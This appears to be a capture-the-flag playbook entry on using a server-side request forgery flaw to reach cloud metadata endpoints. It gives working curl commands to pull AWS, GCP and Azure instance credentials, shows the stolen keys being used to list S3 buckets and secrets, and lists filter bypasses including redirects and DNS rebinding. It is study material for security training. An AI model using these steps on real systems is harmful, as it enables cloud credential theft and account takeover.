---
id: ssrf-cloud-metadata-credential-theft
category: WEB
tags: [ssrf, cloud-metadata, imds, imdsv1, imdsv2, aws, gcp, azure, 169-254-169-254, link-local, temporary-credentials, instance-metadata, iam-role, gopher, redirect-bypass, dns-rebinding]
tools: []
manuals: []
title: "SSRF to cloud metadata (169.254.169.254): steal instance credentials"
difficulty: medium
created: 2026-12-14
updated: 2026-12-14
related: [ssrf-internal-microservice-ip-leak, ssrf-lfi-filter-bypass, xxe-external-entity-file-read]
---

## How to recognize this pattern

- You already have an SSRF primitive (a parameter the server fetches: `url`, `webhook`, `image`,
  `avatar`, a PDF/screenshot renderer, a feed importer) **and** the box is cloud-hosted (AWS/GCP/
  Azure — hints: an `.amazonaws.com` asset, an EC2/Lambda vibe, a `metadata` mention in the prompt).
- The intended target is the **link-local metadata endpoint** `169.254.169.254`, which hands out the
  instance's temporary IAM credentials to anyone who can make a request *from the instance*.
- The flag is usually reached via those credentials (an S3 bucket, a secrets manager) or is the
  credential blob itself.

## Method

### 1. AWS — IMDSv1 (no token, one request)
```bash
B="http://169.254.169.254/latest/meta-data"
curl -s "$B/"                                   # list entries
curl -s "$B/iam/security-credentials/"          # -> <RoleName>
curl -s "$B/iam/security-credentials/<RoleName>" # -> AccessKeyId / SecretAccessKey / Token
```
Feed those through the vulnerable parameter (URL-encode as needed):
```
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

### 2. AWS — IMDSv2 (token-gated, two requests)

IMDSv2 needs a `PUT` to get a short-lived token, then the token in a header. A plain GET-only SSRF
**cannot** do IMDSv2 unless it lets you set the method/headers (e.g. a `gopher://` primitive or a
full request-smuggling SSRF):
```bash
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/<Role>"
```
If the SSRF is GET-only and the target is IMDSv2, that's the intended wall — pivot to another
internal service (see related) instead of burning time.

### 3. GCP and Azure (always need a header)
```bash
# GCP: requires Metadata-Flavor: Google
curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"
# Azure: requires Metadata: true, and api-version
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

### 4. Use the stolen credentials
```bash
export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity
aws s3 ls                      # then: aws s3 cp s3://<bucket>/flag.txt -
aws secretsmanager list-secrets
```

### 5. Reach 169.254.169.254 when it's blocked

If the SSRF filter blocks the literal IP, reuse the representation list from
`ssrf-lfi-filter-bypass` (decimal `2852039166`, octal, hex, IPv6-mapped), plus:
- an attacker-controlled page that **302-redirects** to the metadata URL (many fetchers follow it);
- DNS rebinding (a host that resolves to a public IP on the validation request, then to
  `169.254.169.254` on the fetch).

## Gotchas

- IMDSv2 is the common blocker: no custom method/headers → no token → no creds. Confirm the SSRF
  primitive's capabilities (GET-only vs header control vs `gopher://`) before assuming the vector.
- The credentials are **temporary** — grab the `Token` and act fast; expired creds just 403.
- Match on the JSON credential shape (`AccessKeyId`), not status codes; renderers often 200 on error.
- Not every cloud-hosted SSRF wants metadata — the leaked internal service (see
  `ssrf-internal-microservice-ip-leak`) is sometimes the real path.

## Related / Cross-reference

- `ssrf-internal-microservice-ip-leak`: enumerate internal services once you have an SSRF; the
  pivot when metadata is walled off.
- `ssrf-lfi-filter-bypass`: the full IP/scheme filter-bypass candidate list to reach the link-local IP.
- `xxe-external-entity-file-read`: XXE can be the SSRF primitive that reaches the metadata endpoint.
